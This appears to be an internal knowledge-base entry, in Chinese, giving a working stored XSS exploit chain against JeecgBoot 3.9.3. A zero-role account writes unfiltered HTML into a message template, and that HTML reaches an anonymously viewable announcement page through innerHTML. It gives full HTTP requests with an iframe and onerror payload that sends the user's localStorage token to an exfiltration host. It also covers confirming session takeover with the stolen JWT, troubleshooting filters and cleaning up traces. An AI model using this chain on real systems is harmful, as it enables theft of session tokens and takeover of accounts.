# 零角色写侧：sysMessageTemplate → sys_announcement → 匿名 show 页 innerHTML

> 本条只讲**写侧通道**与判据。渲染 sink、token 外带、阴性对照的完整内容见 kb#43563
> （`jeecgboot-3.9.3-sys-annountcement-show-id-零凭据公告详情页存储型-xss`）；
> 模板模块的 BFLA/Freemarker 边界见 kb#50410。

## 0. 为什么需要这条

kb#43563 的写侧前提是「账号能写公告」，且 `POST /sys/annountCement/add` 有服务端 HTML 白名单
（原生 `<iframe>`/`<object>`/`<embed>` 被剥成空串，`on*` 只放过斜杠分隔写法）。
本通道把它降为 **任意可登录账号（零角色即可）**，且模板内容**不做 HTML 过滤**：

```
/sys/message/sysMessageTemplate/add  (HTML 原样入库)
        ↓
/sys/message/sysMessageTemplate/sendMsg  → sender=system 渲染 → sys_announcement.msg_content
        ↓
GET /sys/annountCement/show/{id}  (零凭据) → contentContainer.innerHTML = richText
```

## 1. 前置

- JeecgBoot 3.x/Pro 3.9.3，前缀 `/jeecgboot`（从 `/_app.config.js` 读 `VITE_GLOB_API_URL`）。
- 任意已登录 `sys_user`；`GET /sys/user/queryUserRole` 回 `510` 也可用（BFLA 见 kb#50410，
  该接口上的 `@RequiresPermissions("system:messageTemplate:*")` 实测不生效）。
- `curl --noproxy '*'`；python `requests.Session().trust_env = False`；串行 ≥3s。
- 直连部署（源站 IP + `Host: <后台域>`）时不要走 CDN。

## 2. 阴性对照（先做，决定是否必须走模板）

```http
POST /jeecgboot/sys/annountCement/add
X-Access-Token: <零角色 token>
Content-Type: application/json

{"titile":"ctl","msgContent":"<iframe id=__c src=https://<CONTROL>/s/1></iframe><img src=/x.png onerror=alert(1)>",
 "msgCategory":"1","msgType":"USER","userIds":"<本人 userId>","priority":"M","sender":"x",
 "sendStatus":"0","noticeType":"system"}

GET /jeecgboot/sys/annountCement/queryById?id=<id>
```

回读 `msgContent` 长度为 0（或只剩无害标签）⇒ add 侧过滤生效，**改走模板通道**。

## 3. 写侧两步

```http
POST /jeecgboot/sys/message/sysMessageTemplate/add
X-Access-Token: <零角色 token>
Content-Type: application/json

{"templateCode":"probe_x1","templateName":"probe_x1","templateType":"1",
 "templateContent":"<iframe id=\"__c\" src=\"https://<CONTROL>/s/<ID>\" style=\"position:fixed;width:0;height:0;left:-1000px;border:0\"></iframe><img src=\"/miss.png\" onerror=\"new Image().src='https://<EXFIL>/b?t='+encodeURIComponent(localStorage.TOKEN__||'')\">"}
```

```http
POST /jeecgboot/sys/message/sysMessageTemplate/sendMsg
X-Access-Token: <零角色 token>
Content-Type: application/json

{"msgType":"system","receiver":"<本人用户名>","templateCode":"probe_x1","testData":"{}"}
```

均回 `{"code":200}`。要点：**templateContent 里不要出现 `${...}`**，否则 Freemarker 会求值、
失败即整体报错；纯 HTML 是恒等透传。

## 4. 落库 / 投递 / 渲染判据

```http
GET /jeecgboot/sys/annountCement/list?column=createTime&order=desc
→ 最新行 msgContent 逐字含 iframe+onerror（实测 len=824），sender=null（= system）

GET /jeecgboot/sys/annountCement/vue3List            # 目标用户 token，result[0].msgContent 含载荷
GET /jeecgboot/sys/sysAnnouncementSend/getMyAnnouncementSend   # records[0].msgContent 含载荷
```

匿名渲染（零 token）：

```bash
curl -sk --noproxy '*' -D hdr.txt -o body.html \
  "https://<HOST>/jeecgboot/sys/annountCement/show/<公告id>"
grep -n 'let richText' body.html                  # 载荷原样进模板字符串
grep -c 'contentContainer.innerHTML' body.html    # ≥1 = sink
grep -iE '^content-security-policy|^x-frame-options' hdr.txt   # 应为空
```

浏览器侧（Playwright，`--no-proxy-server`）：匿名加载 → `iframe` 元素存在、
`page.on("request")` 出现对控制域的真实 GET、`requestfailed=[]`、验证者端点收到 beacon；
预置 `localStorage['TOKEN__']=<已知 token>` 后重载 → beacon 携带 164B JWT；
再用该 token 打 `GET /sys/user/getUserInfo` 回 200 且 username 正确 = **活会话**，才算接管。

## 5. 失败原因速查

| 现象 | 原因 |
|---|---|
| sendMsg 200 但 msgContent 为空 | templateContent 含 `${}`，求值失败整体报错 |
| 回读变 `&lt;iframe&gt;` | 该版本 sendMsg 走了转义分支，回退到 kb#43563 的 `\u003c` / `<svg/onload=>` |
| show/{id} 404「路径不存在」 | 公告 `sendStatus != 1` |
| DOM 有载荷但 title 不变 | 页面有 CSP `script-src` 或 iframe sandbox 缺 `allow-scripts` |
| 匿名访问 401 | 打成了 `/annountCement/list` 或 `downLoadFiles`（需 token），不是 `show/{id}` |
| 想用 parseTemplateByCode 判型 | 该叶只做 `${key}` 字面 replace，不求值（kb#50410） |

## 6. 清场

```http
DELETE /jeecgboot/sys/message/sysMessageTemplate/delete?id=<模板id>
DELETE /jeecgboot/sys/annountCement/delete?id=<公告id>
```

回读模板列表与公告列表为空（total=0）才算干净。